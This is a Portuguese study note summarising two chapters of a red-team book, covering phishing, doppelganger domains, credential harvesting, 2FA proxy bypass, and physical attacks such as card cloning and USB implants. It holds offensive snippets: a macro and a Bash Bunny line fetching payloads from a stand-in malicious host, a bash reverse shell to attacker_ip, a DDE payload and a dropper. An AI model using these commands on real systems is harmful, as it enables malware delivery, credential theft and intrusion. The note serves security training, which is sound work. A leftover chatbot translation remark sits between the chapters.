---
tipo: referência
notion_id: 1c3b843c69aa815ba573c2bd1b3c45e5
fonte_url: https://app.notion.com/p/1c3b843c69aa815ba573c2bd1b3c45e5
titulo_original: 'Capítulo: The Screen'
caminho_original:
- GDS Defence
- Conteúdo
- 'Biblioteca '
- Biblioteca
- The Hacker Playbook 3
- Capítulos
tags_originais:
- Engenharia Social
ultima_edicao_origem: '2025-03-27T17:46:52.317Z'
tags:
- area/red-team-e-avaliacao-de-seguranca
- tipo/referencia
- origem/gds-defence
- tema/conscientizacao
- estudo/capitulo
estado_importacao: completa
fonte_exportacao: 99 - Anexos/GDS Defence/Conteúdo/Biblioteca/Biblioteca/The Hacker Playbook 3/Capítulos/Capítulo The Screen 1c3b843c69aa815ba573c2bd1b3c45e5.md
cobertura_conteudo: completa
responsavel: gds_area_14
estado_pendencia: sem_pendencias_identificadas
pendencias: []
papel_estudo: capitulo
obra: The Hacker Playbook 3
capitulo: 5
ordem_leitura: 10
---
# 05 - The Screen

[[14 - Red Team e avaliação de segurança/Livros/The Hacker Playbook 3/00 - Índice - The Hacker Playbook 3|The Hacker Playbook 3]]  ·  [[14 - Red Team e avaliação de segurança/Livros/The Hacker Playbook 3/05 - Exercícios do capítulo 5|Prática]]  ·  [[14 - Red Team e avaliação de segurança/Livros/The Hacker Playbook 3/04 - The Drive|← Anterior]]  ·  [[14 - Red Team e avaliação de segurança/Livros/The Hacker Playbook 3/06 - The Onside Kick|Próximo →]]

Tags: Engenharia Social
Capítulo: 5

# Capítulo 5: A Tela - Engenharia Social

### **Introdução**

A engenharia social continua a ser uma das formas mais eficazes de comprometer uma organização. Mesmo com defesas técnicas robustas, os seres humanos continuam sendo o elo mais fraco na segurança da informação. Este capítulo explora técnicas avançadas de engenharia social, desde a criação de campanhas de phishing até o uso de ferramentas para clonar páginas de autenticação e contornar a autenticação de dois fatores (2FA).

Espaço para **diagrama de ataque de engenharia social**.

---

### **Construindo suas Campanhas de Engenharia Social**

Ao criar uma campanha de engenharia social, o planejamento e a execução são tão importantes quanto em um ataque técnico. Isso inclui escolher os alvos certos, personalizar os e-mails ou mensagens, e utilizar técnicas avançadas para aumentar a taxa de sucesso.

### **Fases de uma campanha de engenharia social:**

1. **Reconhecimento**: Coletar informações sobre os alvos (nomes, cargos, e-mails, etc.).
2. **Configuração**: Criar domínios falsos ou servidores maliciosos para hospedar páginas falsas ou coletar dados.
3. **Execução**: Enviar e-mails ou mensagens contendo iscas (phishing, malware, links maliciosos).
4. **Exfiltração**: Capturar credenciais ou implantar malware no sistema do alvo.

Espaço para **imagem ilustrativa do ciclo de uma campanha de engenharia social**.

---

### **Domínios Dublê (Doppelganger Domains)**

Uma técnica popular em campanhas de engenharia social é a criação de domínios dublê. Esses domínios são variantes muito próximas dos domínios oficiais da empresa-alvo, com pequenas modificações que podem passar despercebidas pelos alvos. Por exemplo:

- **exemplo.com** → **examp1e.com** (substituindo um "l" por "1")
- **empresa.com** → **empresa-security.com**

Ao registrar esses domínios, você pode usá-los para enviar e-mails que parecem legítimos ou criar páginas falsas para capturar credenciais. Ferramentas como **URLCrazy** ajudam a gerar automaticamente variações de domínios.

Espaço para **captura de tela de URLCrazy gerando domínios dublê**.

---

### **Como Clonar Páginas de Autenticação**

Uma técnica comum para capturar credenciais é clonar uma página de login legítima, como o portal de login de uma empresa ou um serviço em nuvem (como o Office 365). Ferramentas como **Social-Engineer Toolkit (SET)** permitem clonar facilmente páginas web e configurar servidores para capturar os dados inseridos pelos usuários.

Exemplo básico de uso do **SET** para clonar uma página:

```bash
setoolkit
1) Social Engineering Attacks
2) Website Attack Vectors
3) Credential Harvester Attack Method
2) Site Cloner
```

Você então pode inserir o URL legítimo da página que deseja clonar, e o SET fará o trabalho de criar uma réplica.

Espaço para **captura de tela do SET clonando uma página**.

---

### **Captura de Credenciais com 2FA**

Contornar a autenticação de dois fatores (2FA) é um desafio crescente para os atacantes. Embora muitos serviços utilizem 2FA, é possível capturar credenciais e tokens de autenticação ao mesmo tempo usando técnicas de proxy reverso, onde o usuário insere suas credenciais e o código de 2FA em uma página falsa, que então transmite esses dados para o site real.

Ferramentas úteis incluem:

- **Evilginx**: Um framework para ataques de proxy reverso que captura credenciais e tokens 2FA.
- **Modlishka**: Outro proxy reverso que captura tokens de autenticação.

Exemplo básico de configuração do **Evilginx**:

```bash
evilginx -p phishlets/example.yml
```

Espaço para **diagrama de fluxo de ataque de proxy reverso usando Evilginx**.

---

### **Phishing**

O phishing é uma das técnicas mais comuns de engenharia social. Enviar e-mails que parecem vir de fontes confiáveis, como departamentos de TI ou recursos humanos, pode induzir os alvos a clicarem em links maliciosos ou baixarem arquivos infectados.

### **Microsoft Word/Excel com Macros**

Uma técnica muito usada é o envio de arquivos do Microsoft Word ou Excel que contêm macros maliciosas. Ao abrir o documento e habilitar as macros, o malware é executado no sistema da vítima.

Exemplo de código VBA para uma macro maliciosa:

```
Sub AutoOpen()
    Shell ("powershell -ExecutionPolicy Bypass -NoProfile -WindowStyle Hidden -Command 'Invoke-WebRequest -Uri http://malicious.com/payload.exe -OutFile C:\payload.exe; Start-Process C:\payload.exe'")
End Sub
```

Espaço para **captura de tela de um documento Word com macros maliciosas**.

### **Arquivos Office Sem Macros - DDE**

Outra técnica que não envolve macros é o uso do **DDE (Dynamic Data Exchange)** para executar comandos maliciosos. Esta técnica pode ser usada em documentos do Word ou Excel, solicitando ao usuário que atualize o conteúdo do documento, o que aciona a execução do código.

Exemplo de uso de DDE:

```bash
{DDEAUTO c:\\windows\\system32\\cmd.exe "/c calc.exe"}
```

Espaço para **captura de tela de uma janela de DDE em execução**.

---

### **Payloads Ocultos e Encriptados**

Para evitar a detecção por soluções de antivírus, muitas campanhas de phishing usam payloads ocultos ou encriptados. Esses payloads podem ser enviados através de arquivos zip protegidos por senha ou até mesmo incorporados em documentos PDF.

### **Exemplo de Criptografia de Payload**

Uma técnica comum é usar PowerShell para baixar e executar um payload que foi previamente encriptado. O código PowerShell faz o download do arquivo, o descriptografa e o executa, tudo em memória, minimizando as chances de detecção.

Exemplo de comando PowerShell para executar um payload encriptado:

```powershell
$encrypted = 'Base64EncodedPayload'
$bytes = [System.Convert]::FromBase64String($encrypted)
[System.IO.File]::WriteAllBytes('C:\malware.exe', $bytes)
Start-Process 'C:\malware.exe'
```

Espaço para **diagrama de fluxo de um ataque com payload oculto**.

---

### **Explotando Jenkins Interno com Engenharia Social**

O **Jenkins**, uma popular ferramenta de integração contínua (CI), é um alvo valioso para ataques internos. Muitas vezes, instâncias do Jenkins expostas ou mal configuradas podem permitir que um atacante suba artefatos maliciosos que são executados automaticamente nos servidores da empresa.

### **Técnicas de Exploração do Jenkins**

1. **Obtenção de credenciais de administração**: Capturar credenciais por meio de phishing.
2. **Execução de código remoto**: Usar a interface do Jenkins para executar comandos no servidor.
3. **Pós-exploração**: Mover-se lateralmente dentro da rede ou instalar backdoors para acesso futuro.

Exemplo de comando no Jenkins para executar um shell reverso:

```bash
bash -i >& /dev/tcp/attacker_ip/8080 0>&1
```

Espaço para **imagem de um ataque explorando Jenkins**.

---

### **Conclusão**

A engenharia social continua a ser uma das formas mais eficazes de atacar uma organização. Desde a criação de campanhas de phishing até o uso de domínios dublê e técnicas de bypass de 2FA, os ataques de engenharia social exploram a vulnerabilidade humana para alcançar sucesso. Este capítulo destacou técnicas avançadas que podem ser usadas para comprometer sistemas e redes sem depender de vulnerabilidades técnicas.

Espaço para **imagem final resumindo o ciclo de ataques de engenharia social**.

---

Essa é a tradução completa do **Capítulo 5: A Tela - Engenharia Social**. Podemos seguir para o próximo capítulo ou ajustar algum detalhe conforme necessár

---

# Capítulo 6: O Chute Curto - Ataques Físicos

### **Introdução**

Muitas vezes, em uma campanha de Red Team, comprometer um sistema ou uma rede não é possível apenas através de ataques cibernéticos. Em alguns casos, você precisará recorrer a ataques físicos para ganhar acesso à infraestrutura de TI. Esses ataques podem envolver o uso de hardware especializado, clonagem de cartões de acesso, ou até mesmo invadir fisicamente o local.

Este capítulo abordará algumas das técnicas mais comuns e ferramentas usadas para comprometer fisicamente uma organização, desde a clonagem de cartões RFID até a inserção de dispositivos de rede maliciosos.

Espaço para **imagem de ataque físico, como a inserção de um dispositivo em uma porta USB**.

---

### **Clonadores de Leitores de Cartão**

Uma das formas mais eficazes de obter acesso físico a uma instalação é através da clonagem de cartões de acesso RFID ou NFC, que são comumente usados em sistemas de controle de acesso.

### **Clonagem de Cartões RFID**

Os cartões RFID são amplamente utilizados em prédios corporativos e normalmente operam na frequência de 125kHz. Utilizando um dispositivo como o **Proxmark3**, é possível capturar os dados transmitidos pelo cartão e clonar sua assinatura.

Exemplo de uso do Proxmark3 para clonar um cartão RFID:

```bash
proxmark3> hf search
proxmark3> hf mf mifare
proxmark3> hf mf cload <dump file>
```

Espaço para **imagem de um Proxmark3 em uso para clonar um cartão**.

### **Clonagem de Cartões NFC**

Os cartões NFC, que geralmente operam na frequência de 13.56MHz, também podem ser clonados utilizando dispositivos como o **Chameleon Mini**. Esses dispositivos permitem capturar, armazenar e reproduzir a assinatura de um cartão NFC, proporcionando acesso físico a áreas protegidas.

Espaço para **imagem de clonagem de cartão NFC usando o Chameleon Mini**.

---

### **Ferramentas Físicas para Bypass de Pontos de Acesso**

Mesmo sem um cartão de acesso, é possível obter acesso físico a muitas instalações utilizando ferramentas físicas para burlar sistemas de segurança. Esses ataques geralmente exploram falhas de design ou vulnerabilidades em sistemas de controle de acesso e travas eletrônicas.

### **LAN Turtle**

O **LAN Turtle** é um dispositivo compacto que pode ser conectado à rede interna de uma organização. Ele se disfarça de adaptador de rede ou dispositivo USB e, uma vez conectado, pode fornecer acesso remoto à rede interna. Ele pode ser usado para tunelamento de rede, sniffing de tráfego e até mesmo exfiltração de dados.

Comando básico para configurar um **LAN Turtle** para criar um túnel SSH:

```bash
autossh -f -N -R 8080:localhost:22 user@remote-server
```

Espaço para **imagem do LAN Turtle sendo inserido em uma porta USB**.

### **Packet Squirrel**

Semelhante ao LAN Turtle, o **Packet Squirrel** é um dispositivo de rede discreto que pode ser utilizado para interceptar o tráfego de rede, realizar ataques de MitM (Man-in-the-Middle), e criar backdoors persistentes na rede. Uma vez conectado entre um switch e um computador, ele começa a capturar tráfego ou redirecionar dados para um servidor remoto.

Espaço para **imagem do Packet Squirrel em operação, interceptando tráfego de rede**.

### **Bash Bunny**

O **Bash Bunny** é uma ferramenta poderosa para comprometer rapidamente dispositivos conectados via USB. Ele pode ser programado para executar scripts maliciosos ao ser conectado a uma máquina-alvo, permitindo ataques automatizados como injeção de comandos, execução de scripts PowerShell e extração de credenciais.

Exemplo de script **Bash Bunny** para execução de um comando PowerShell:

```bash
QUACK STRING powershell -ExecutionPolicy Bypass -NoProfile -WindowStyle Hidden -Command "IEX (New-Object Net.WebClient).DownloadString('http://malicious.com/payload.ps1')"
```

Espaço para **imagem do Bash Bunny sendo inserido em uma porta USB**.

---

### **Invadindo a CyberSpace Kittens**

Vamos ilustrar como um ataque físico pode ser executado usando a rede da **CyberSpace Kittens (CSK)** como exemplo. Digamos que a CSK tenha um prédio protegido por sistemas de controle de acesso RFID e redes segmentadas internamente.

### **Etapas para comprometer fisicamente a rede CSK:**

1. **Reconhecimento**: Observar o uso de cartões RFID ou NFC e identificar os sistemas de controle de acesso.
2. **Clonagem de Cartão**: Usar um Proxmark3 ou Chameleon Mini para capturar e clonar os cartões de acesso dos funcionários.
3. **Acesso Físico**: Usar o cartão clonado para acessar fisicamente o edifício.
4. **Inserção de Dispositivo**: Conectar um LAN Turtle ou Packet Squirrel em uma porta de rede ou usar um Bash Bunny em um computador desprotegido.
5. **Exfiltração de Dados**: Configurar os dispositivos para capturar tráfego ou enviar comandos maliciosos para a rede.

Espaço para **diagrama mostrando o ataque físico na rede CSK**.

---

### **QuickCreds**

A função **QuickCreds** do Bash Bunny permite capturar rapidamente hashes de autenticação e credenciais quando o dispositivo é conectado a uma máquina. Ele utiliza ferramentas como **Responder** e **Impacket** para interceptar hashes NTLM e exfiltrar credenciais armazenadas.

Exemplo de uso do **QuickCreds** com Bash Bunny:

```bash
QUICKCREDS_RUN responder
```

Espaço para **captura de tela de hashes capturados pelo Bash Bunny**.

---

### **BunnyTap**

O **BunnyTap** é um payload para o Bash Bunny que automatiza o processo de sniffing de rede e ataque Man-in-the-Middle, capturando tráfego e injetando pacotes maliciosos. Ele pode ser usado para comprometer rapidamente a comunicação em redes onde o dispositivo foi conectado.

Espaço para **imagem de BunnyTap sendo usado para sniffing em uma rede**.

---

### **WiFi**

Outra forma comum de realizar ataques físicos é através de redes WiFi mal protegidas. Usar ferramentas de sniffing e cracking de WiFi, como **Aircrack-ng** e **Wifite**, permite comprometer redes WiFi que não estão devidamente configuradas.

### **Ataques Comuns em WiFi:**

- **Captura de handshake WPA2**: Capturar o handshake de autenticação WPA2 e tentar crackear offline.
- **Ataque de WPS**: Explorar vulnerabilidades no WPS (Wi-Fi Protected Setup) para obter acesso a redes WiFi.
- **Evil Twin Attack**: Configurar um ponto de acesso malicioso que imita o ponto de acesso legítimo da rede, capturando credenciais quando os usuários tentam se conectar.

Exemplo de uso do **Aircrack-ng** para crackear uma senha WPA2:

```bash
aircrack-ng -w wordlist.txt -b 00:11:22:33:44:55 capture_file.cap
```

Espaço para **imagem do Aircrack-ng capturando tráfego WiFi**.

---

### **Conclusão**

Os ataques físicos são uma parte crítica de qualquer campanha de Red Team. Embora muitos enfoquem na exploração cibernética, a capacidade de comprometer fisicamente uma organização, seja através da clonagem de cartões de acesso ou da inserção de dispositivos maliciosos, é uma habilidade poderosa. Usar dispositivos como o LAN Turtle, Bash Bunny e Proxmark3 oferece um arsenal eficaz para invadir fisicamente uma rede e obter acesso persistente.

Espaço para **imagem final mostrando ferramentas de ataque físico em uso**.
